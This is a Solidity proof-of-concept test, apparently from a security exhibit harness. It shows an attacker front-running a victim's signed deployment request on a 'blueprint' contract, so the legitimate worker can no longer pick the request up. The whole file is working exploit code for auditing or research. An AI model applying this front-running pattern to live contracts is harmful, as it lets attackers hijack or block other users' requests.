// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L02_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant RELAYER = address(0xBEEF);
    uint256 constant VICTIM_PK = 0xA11CE;
    string constant SERVER_URL = "app.crestal.network";

    function _createSignedRequest(bytes32 pid, string memory proposal) private returns (bytes32 reqId) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(RELAYER);
        reqId = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, SERVER_URL, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);

        bytes32 pidA = keccak256("signed-project-A");
        bytes32 pidB = keccak256("signed-project-B");
        bytes32 reqA = _createSignedRequest(pidA, "proposal-A");
        bytes32 reqB = _createSignedRequest(pidB, "proposal-B");

        bytes memory dataA =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA);
        vm.prank(workerAddress);
        bool okBefore = _probe("legitWorkerPickup", address(blueprint), dataA);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        bytes memory dataB =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB);
        vm.prank(workerAddress);
        bool okAfter = _probe("legitWorkerPickup", address(blueprint), dataB);

        assertTrue(okBefore, "legitimate worker could not pick up before attack");
        assertFalse(okAfter, "legitimate worker could still pick up after attacker");
    }
}
